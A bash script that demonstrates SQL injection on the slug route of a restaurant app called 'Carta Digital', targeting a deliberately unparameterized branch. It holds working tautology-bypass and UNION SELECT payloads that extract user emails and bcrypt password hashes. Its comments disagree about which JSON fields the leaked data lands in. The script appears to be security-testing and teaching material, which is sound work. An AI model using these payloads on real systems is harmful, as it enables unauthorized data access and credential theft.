#!/bin/bash
# =============================================================================
# Carta Digital — demo de inyección SQL en GET /api/restaurantes/:slug
#
# Qué demuestra: la rama "sqli-no-sano-v2" (PR #60, intencionalmente NO
# parametrizada en src/models/restauranteModel.ts, función
# obtenerRestaurantePorSlug) concatena el parametro de ruta ":slug"
# directamente dentro del SQL, sin pasar por ningun placeholder ($1). Este
# script explota eso en vivo, contra un entorno donde esa rama este
# desplegada (NUNCA contra main/produccion con la version parametrizada:
# ahi los mismos payloads no deberian hacer nada raro).
#
# Tres pasos:
#   1) Peticion normal, con un slug valido: linea base (200, carta normal).
#   2) Payload de bypass (tautologia ' OR '1'='1' -- ): confirma el punto de
#      inyeccion -- debería devolver una carta aunque el slug no exista.
#   3) Payload UNION: filtra filas de la tabla "usuarios" (id, email,
#      password hasheado con bcrypt, rol) reusando las mismas 10 columnas
#      que espera la consulta original. Si funciona, el bcrypt hash y el
#      email de un usuario real aparecen en los campos "slug"/"fono" del
#      JSON de respuesta.
#
# Uso:
#   ./prueba-sqli-slug.sh http://localhost:3000
#   ./prueba-sqli-slug.sh https://carta-v2-proxy.carlos0tapi.workers.dev
#
# Evidencia: cada respuesta se imprime en pantalla y se guarda completa en
# un .json aparte (uno por paso) junto al CSV resumen.
# =============================================================================
set -uo pipefail

URL="${1:?Uso: ./prueba-sqli-slug.sh https://tu-url (sin barra final)}"
URL="${URL%/}"
SLUG_VALIDO="${2:-africarestobar}"   # cambia esto por un slug real de tu seed si no existe
SALIDA_DIR="${SALIDA_DIR:-evidencia-sqli-$(date +%Y%m%d-%H%M%S)}"
mkdir -p "$SALIDA_DIR"

urlencode() {
  python3 -c 'import sys, urllib.parse; print(urllib.parse.quote(sys.argv[1], safe=""))' "$1"
}

pedir() {
  local nombre="$1" slug_crudo="$2"
  local slug_encoded cuerpo archivo http_code
  slug_encoded=$(urlencode "$slug_crudo")
  archivo="$SALIDA_DIR/$nombre.json"
  echo ""
  echo "== $nombre =="
  echo "slug crudo:     $slug_crudo"
  echo "GET $URL/api/restaurantes/$slug_encoded"
  http_code=$(curl -s -o "$archivo" -w '%{http_code}' --max-time 15 "$URL/api/restaurantes/$slug_encoded")
  cuerpo=$(cat "$archivo")
  echo "HTTP: $http_code"
  echo "Respuesta (guardada en $archivo):"
  echo "$cuerpo" | (command -v jq >/dev/null 2>&1 && jq . || cat)
}

echo "== Demo SQLi — GET /api/restaurantes/:slug (Carta Digital) =="
echo "Objetivo: $URL"
echo "Evidencia en: $SALIDA_DIR/"

# 1) Linea base: slug valido, comportamiento normal.
pedir "01-linea-base" "$SLUG_VALIDO"

# 2) Bypass de autenticacion del WHERE: confirma el punto de inyeccion.
#    El "x" final evita depender de que se preserve un espacio al final de
#    la URL -- solo hace de relleno despues del comentario SQL "--".
pedir "02-bypass-tautologia" "x' OR '1'='1' -- x"

# 3) UNION-based: exfiltra usuarios.email + usuarios.password (hash bcrypt)
#    + usuarios.rol reusando las 10 columnas de la consulta original
#    (r.id, r.nombre, r.slug, r.fono, r.email, r.foto, d.calle, d.numero,
#    d.comuna, d.region). El hash bcrypt y el email reales terminan
#    apareciendo en los campos "nombre" y "slug" del JSON de respuesta.
pedir "03-union-filtra-usuarios" "x' UNION SELECT u.id, u.email, u.password, u.rol, 'FILTRADO-POR-SQLI', 'FILTRADO-POR-SQLI', 'x','x','x','x' FROM usuarios u -- x"

echo ""
echo "== Resumen =="
echo "Si el paso 2 devolvio una carta con HTTP 200 (en vez de 404), el bypass funciono."
echo "Si el paso 3 muestra un hash que empieza con \$2b\$ en el campo \"slug\" del JSON, se filtro la tabla usuarios completa (password hasheado incluido)."
echo "Evidencia completa (3 .json) en: $SALIDA_DIR/"
